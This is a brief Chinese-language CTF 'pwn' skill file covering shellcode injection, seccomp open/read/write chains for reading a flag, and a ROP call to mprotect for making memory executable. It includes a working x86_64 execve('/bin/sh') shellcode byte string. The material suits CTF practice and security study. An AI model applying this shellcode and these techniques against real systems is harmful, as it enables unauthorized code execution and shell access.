---
name: shellcode-orw
when: 可写可执行内存 / NX 关 / seccomp 限制 / 需要 orw 或 mprotect
tags: pwn, shellcode, seccomp, orw
---
# Shellcode / seccomp / ORW

1. **判断**：`<recon>` 或 `pwn_info` 看 NX、seccomp 允许的 syscall。NX 关 → 栈/堆写 shellcode；有 seccomp → 常见 ORW（open/read/write）。
2. **生成**：有 pwntools 用 `asm(shellcraft.sh())`；否则写 `.s` 用 `as --64` + `objcopy -O binary -j .text` 生成，或直接用现成 `execve('/bin/sh')` 字节（x86_64：`48 31 f6 56 48 bf 2f 2f 62 69 6e 2f 73 68 57 54 5f 6a 3b 58 99 0f 05`）。
3. **落点**：栈地址受 ASLR 影响 → 泄露栈地址或写到 `.bss` 再跳；确认输入函数不截断 `\0`/`\n`。
4. **ORW**：`open("flag",0)` → `read(fd, bss, 0x100)` → `write(1, bss, 0x100)`；路径串放 shellcode 后用 `lea rdi,[rip+flag]`；代码太长用 stager `read(0,bss,n)` 二段载入。
5. **NX 开**：ROP 调 `mprotect(page, 0x1000, 7)`（syscall 10）再跳 shellcode，参数用 pop rdi/rsi/rdx。
6. 本地实跑；崩溃先查对齐/地址/坏字符；`session` 发 hex 可精确验证字节。
